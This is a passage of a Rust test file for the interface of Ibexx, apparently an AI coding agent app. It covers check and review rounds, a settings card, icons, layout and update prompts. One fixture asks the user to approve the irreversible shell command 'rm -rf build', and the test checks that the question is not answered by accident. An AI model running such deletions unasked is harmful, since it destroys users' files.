        const sent = made("send")[0];
        const after = { mode: mode(), hidden: line.hidden };
        emit("ibexx-event", { tab: 0, type: "check", round: 1, command: "cargo test", code: 101, passed: false, tail: "..." });
        emit("ibexx-event", { tab: 0, type: "check", round: 2, command: "cargo test", code: 0, passed: true });
        emit("ibexx-event", { tab: 0, type: "review", round: 2, passed: false, said: "No test for the flag." });
        emit("ibexx-event", { tab: 0, type: "round_undone", round: 3, command: "cargo test", to: "a", kept: "b" });
        emit("ibexx-event", { tab: 0, type: "review", round: 4, passed: true, said: "" });
        await tick();
        const lines = [...document.querySelectorAll("#transcript .round")].map((line) => [line.className, line.textContent]);
        // the next message goes without them
        await begin("and another thing");
        return { hiddenAtFirst, shown, typedAuto, offByPlan, planOff, until: sent.until, review: sent.review, planFirst: sent.planFirst, after, lines, calls: made("send").length };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["hiddenAtFirst"], true);
    assert_eq!(result["shown"], true);
    assert_eq!(result["typedAuto"], "auto");
    assert_eq!(result["offByPlan"], true);
    assert_eq!(result["planOff"], "Until done");
    assert_eq!(
        result["until"],
        serde_json::json!(["cargo test", "npm run lint"])
    );
    assert_eq!(result["review"], true);
    assert_eq!(result["planFirst"], false);
    assert_eq!(
        result["after"],
        serde_json::json!({"mode": "Chat", "hidden": true})
    );
    assert_eq!(
        result["lines"],
        serde_json::json!([
            ["round failed", "Round 1: cargo test failed (exit 101)"],
            ["round passed", "Round 2: cargo test passed"],
            [
                "round failed",
                "Round 2: the reviewer says FAIL: No test for the flag."
            ],
            [
                "round failed",
                "Round 3: its changes broke a check that passed before, and were undone"
            ],
            ["round passed", "Round 4: the reviewer says PASS"]
        ])
    );
}

#[test]
fn a_message_without_until_done_is_sent_as_before() {
    let Some(result) = page(
        r##"
        await begin("hello");
        const sent = made("send")[0];
        return { until: sent.until, review: sent.review };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["until"], serde_json::Value::Null);
    assert_eq!(result["review"], false);
}

#[test]
fn the_settings_card_keeps_headers_it_does_not_show_shows_the_files_folder_and_holds_a_question_back(
) {
    let Some(result) = page(
        r##"
        replies.prefs = {
          topo: true, diagnostics: true, shorten: true, delegate: false, scripting: false, fallback: [],
          servers: [{ name: "relay", target: "https://relay.example/mcp", headers: [["Authorization", "Bearer ${T}"], ["X-Team", "blue"], ["X-Env", "dev"]] }],
          file: "C:\\Users\\you\\.ibexx\\settings.json",
        };
        replies.set_fallback = () => replies.prefs;
        replies.set_servers = () => replies.prefs;
        replies.show_folder = () => null;
        // a question is open, and then the settings card over it
        await begin("run it");
        emit("ibexx-ask", { tab: 0, id: 7, tool: "shell", effect: "irreversible", detail: "rm -rf build", forever: null });
        await settle();
        document.getElementById("prefs-open").click();
        for (let n = 0; n < 4; n++) await tick();
        press(document, "1");
        press(document, "Enter");
        await tick();
        const answeredBehind = made("answer").length;
        document.getElementById("prefs-file").click();
        await tick();
        document.getElementById("prefs-done").click();
        for (let n = 0; n < 6; n++) await tick();
        return { answeredBehind, folder: made("show_folder"), servers: made("set_servers")[0].servers, closed: document.getElementById("prefs").hidden };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["answeredBehind"], 0,
        "a key answered a question behind the card"
    );
    assert_eq!(
        result["folder"],
        serde_json::json!([{"path": "C:\\Users\\you\\.ibexx"}])
    );
    assert_eq!(
        result["servers"],
        serde_json::json!([{"name": "relay", "target": "https://relay.example/mcp", "headers": [["Authorization", "Bearer ${T}"], ["X-Team", "blue"], ["X-Env", "dev"]]}])
    );
    assert_eq!(result["closed"], true);
}

#[test]
fn every_icon_that_is_asked_for_is_drawn_once() {
    let ui = Path::new(env!("CARGO_MANIFEST_DIR")).join("app").join("ui");
    let html = fs::read_to_string(ui.join("index.html")).unwrap();
    let script = fs::read_to_string(ui.join("app.js")).unwrap();
    let drawn: Vec<&str> = regex::Regex::new(r#"<symbol id="([^"]+)""#)
        .unwrap()
        .captures_iter(&html)
        .map(|found| found.get(1).unwrap().as_str())
        .collect();
    for id in &drawn {
        assert_eq!(
            drawn.iter().filter(|other| other == &id).count(),
            1,
            "{id} is drawn twice"
        );
    }
    let asked = regex::Regex::new(r##"href="#([^"]+)"|"(i-[a-z-]+)""##).unwrap();
    for (from, text) in [("index.html", &html), ("app.js", &script)] {
        for found in asked.captures_iter(text) {
            let id = found.get(1).or(found.get(2)).unwrap().as_str();
            assert!(
                drawn.contains(&id),
                "{from} asks for {id}, which is not drawn"
            );
        }
    }
    // the icons are the app's own: a face carries its fill, and the few that are lines are named
    let lines = [
        "i-win-min",
        "i-win-max",
        "i-win-restore",
        "i-win-close",
        "i-dot",
        "i-working",
    ];
    let symbol = regex::Regex::new(r#"(?s)<symbol id="([^"]+)"[^>]*>(.*?)</symbol>"#).unwrap();
    for found in symbol.captures_iter(&html) {
        let (id, body) = (
            found.get(1).unwrap().as_str(),
            found.get(2).unwrap().as_str(),
        );
        if id == "mark" || lines.contains(&id) {
            continue;
        }
        assert!(
            body.contains(r#"fill="currentColor""#),
            "{id} is not drawn as the app's own icons are"
        );
    }
}

#[test]
fn a_new_sessions_card_stays_in_view_in_a_short_window_and_a_hidden_tabs_stays_hidden() {
    let Some(result) = page(
        r##"
        // a second new session, from the + button: the first one's pane is put away
        document.getElementById("fresh").click();
        await tick();
        const panes = [...document.querySelectorAll("#transcript .tab-pane")];
        const shown = panes.map((pane) => getComputedStyle(pane).display !== "none");
        // the window made short: the conversation's box has 220 pixels
        const transcript = document.getElementById("transcript");
        transcript.style.flex = "none";
        transcript.style.height = "220px";
        await frame();
        const card = document.querySelector("#transcript .tab-pane.on .glance");
        const box = transcript.getBoundingClientRect();
        const at = card.getBoundingClientRect();
        return {
          shown,
          // a fixed offset from the top put the card's top below the box's bottom
          top: at.top >= box.top && at.top < box.bottom - 40,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["shown"], serde_json::json!([false, true]));
    assert_eq!(result["top"], true);
}

#[test]
fn a_newer_release_shows_the_update_button_and_its_card_once_and_later_keeps_the_button() {
    let Some(result) = page(
        r##"
        replies.update_check = { version: "0.9.8", current: "0.9.7" };
        await lookForUpdate();
        await tick();
        const button = document.getElementById("update");
        const card = document.getElementById("update-pop");
        const box = (node) => node.getBoundingClientRect();
        const shown = (node) => !node.hidden && box(node).width > 0;
        const first = {
          button: shown(button), card: shown(card), words: button.textContent.trim(),
          title: document.getElementById("update-title").textContent,
          line: document.getElementById("update-line").textContent,
          beforeSettings: !!(button.compareDocumentPosition(document.getElementById("prefs-open")) & Node.DOCUMENT_POSITION_FOLLOWING),
          inHeader: !!button.closest(".frame.top"),
          // the card hangs from the button, its right edge under the button's, inside the window
          rightEdges: Math.round(box(card).right - box(button).right),
          inside: box(card).right <= innerWidth && box(card).left >= 0,
          focused: document.activeElement && document.activeElement.id,
          // no download yet: no bar beside the word
          bar: box(document.getElementById("update-meter")).width,
        };
        document.getElementById("update-later").click();
        await tick();
        const later = { button: shown(button), card: shown(card) };
        // looked for again, the same version: the card does not come back by itself
        await lookForUpdate();
        await tick();
        const again = { button: shown(button), card: shown(card), offered: localStorage.getItem("update-offered") };
        button.click();
        await tick();
        const pressed = shown(card);
        document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape" }));
        await tick();
        return { first, later, again, pressed, escaped: !shown(card) };
        "##,
    ) else {
        return;
    };
    let first = &result["first"];
    assert_eq!(first["button"], true, "{result}");
    assert_eq!(first["card"], true, "{result}");
    assert_eq!(first["words"], "Update");
    assert_eq!(first["title"], "Ibexx 0.9.8 is out");
    assert_eq!(first["line"], "You have 0.9.7. Ibexx restarts to finish.");
    assert_eq!(
        first["beforeSettings"], true,
        "at the right, before Settings"
    );
    assert_eq!(first["inHeader"], true);
    assert!(first["rightEdges"].as_i64().unwrap().abs() <= 1, "{result}");
    assert_eq!(first["inside"], true, "{result}");
    assert_eq!(first["focused"], "update-go");
    assert_eq!(first["bar"], 0, "{result}");
    assert_eq!(result["later"]["button"], true, "Later keeps the button");
    assert_eq!(result["later"]["card"], false);
    assert_eq!(
        result["again"]["card"], false,
        "the card comes once a version"
    );
    assert_eq!(result["again"]["offered"], "0.9.8");
    assert_eq!(result["pressed"], true, "the button opens it again");
    assert_eq!(result["escaped"], true);
}

#[test]
fn no_newer_release_or_no_answer_leaves_the_top_bar_as_it_was() {
    let Some(result) = page(
        r##"
        const hidden = () => document.getElementById("update").hidden && document.getElementById("update-pop").hidden;
        replies.update_check = null;
        await lookForUpdate();
        const latest = hidden();
        replies.update_check = () => Promise.reject("error sending request: offline");
        await lookForUpdate();
        return { latest, offline: hidden(), said: document.getElementById("state").textContent };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["latest"], true, "{result}");
    assert_eq!(result["offline"], true, "{result}");
    assert!(!result["said"].as_str().unwrap().contains("offline"));
}

#[test]
fn update_now_waits_for_work_to_end_then_shows_the_download_and_says_why_it_failed() {
    let Some(result) = page(
        r##"
        replies.update_check = { version: "0.9.8", current: "0.9.7" };
        let tries = 0;
        replies.update_install = () => (++tries === 1 ? Promise.reject("busy") : new Promise(() => {}));
        await lookForUpdate();
        await tick();
        const button = document.getElementById("update");
        const words = () => document.getElementById("update-words").textContent;
        const meter = document.getElementById("update-meter");
        // every label the button shows, in turn
        const said = [];
        new MutationObserver(() => said.push(words())).observe(document.getElementById("update-words"), { childList: true, characterData: true, subtree: true });
        document.getElementById("update-go").click();
        for (let i = 0; i < 40 && button.title !== "Ibexx updates when the work under way ends"; i++) await tick();
        const waiting = { card: !document.getElementById("update-pop").hidden, title: button.title };
        await new Promise((done) => setTimeout(done, 3200));
        await tick();
        const going = { tries, said, words: words(), meter: !meter.hidden };
        await emit("ibexx-update-progress", { done: 50, total: 200 });
        const filled = meter.firstElementChild.style.width;
        // pressed again while it installs: nothing more is started
        button.click();
        await tick();
        const pressedAgain = { tries, card: !document.getElementById("update-pop").hidden };
        return { waiting, going, filled, pressedAgain };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["waiting"]["card"], false, "{result}");
    // it waited, said so, and went on once the work had ended
    assert_eq!(
        result["going"]["said"],
        json!(["Updating", "Waiting", "Updating"]),
        "{result}"
    );
    assert_eq!(
        result["waiting"]["title"],
        "Ibexx updates when the work under way ends"
    );
    assert_eq!(
        result["going"]["tries"], 2,
        "asked again once the work ended"
    );
    assert_eq!(result["going"]["words"], "Updating");
    assert_eq!(result["going"]["meter"], true);
    assert_eq!(result["filled"], "25%");
    assert_eq!(result["pressedAgain"]["tries"], 2);
    assert_eq!(result["pressedAgain"]["card"], false);

    let Some(failed) = page(
        r##"
        replies.update_check = { version: "0.9.8", current: "0.9.7" };
        replies.update_install = () => Promise.reject("The signature verification failed");
        await lookForUpdate();
        await tick();
        document.getElementById("update-go").click();
        for (let i = 0; i < 40 && document.getElementById("update-pop").hidden; i++) await tick();
        return {
          words: document.getElementById("update-words").textContent,
          card: !document.getElementById("update-pop").hidden,
          line: document.getElementById("update-line").textContent,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(failed["words"], "Update", "{failed}");
    assert_eq!(failed["card"], true);
    assert_eq!(
        failed["line"],
        "The update did not go through: the signature verification failed"
    );
}

#[test]
fn the_update_button_and_its_card_show_on_the_home_screen_where_the_app_opens() {
    // the app opens on its home screen, whose top bar shows only the window's buttons: there
    // the button and its card were in the page and seen by no one
    let Some(result) = page_after(
        "window.keepHome = true;",
        r##"
        await tick();
        replies.update_check = { version: "0.9.8", current: "0.9.7" };
        await lookForUpdate();
        await tick();
        const box = (node) => node.getBoundingClientRect();
        const seen = (node) => box(node).width > 0 && box(node).height > 0 && getComputedStyle(node).visibility !== "hidden";
        const button = document.getElementById("update");
        const card = document.getElementById("update-pop");
        // on top, where it is: the topmost thing at the button's middle is the button
        const at = document.elementFromPoint(box(button).left + box(button).width / 2, box(button).top + box(button).height / 2);
        return {
          home: document.body.classList.contains("at-home"),
          button: seen(button), card: seen(card), onTop: !!(at && at.closest("#update")),
          inside: box(card).right <= innerWidth && box(card).left >= 0 && box(card).top >= 0,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["home"], true, "{result}");
    assert_eq!(result["button"], true, "{result}");
    assert_eq!(result["card"], true, "{result}");
    assert_eq!(result["onTop"], true, "{result}");
    assert_eq!(result["inside"], true, "{result}");
}
